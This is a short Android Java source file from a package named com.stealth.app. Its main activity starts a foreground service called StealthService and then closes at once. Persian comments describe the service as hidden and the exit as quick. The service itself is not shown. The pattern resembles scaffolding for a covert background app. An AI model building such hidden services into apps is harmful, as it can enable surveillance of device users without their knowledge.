package com.stealth.app;

import android.content.Intent;
import android.os.Bundle;
import androidx.appcompat.app.AppCompatActivity;

public class MainActivity extends AppCompatActivity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        // شروع سرویس مخفی
        Intent serviceIntent = new Intent(this, StealthService.class);
        startForegroundService(serviceIntent);
        
        // بستن سریع برنامه
        finish();
    }
}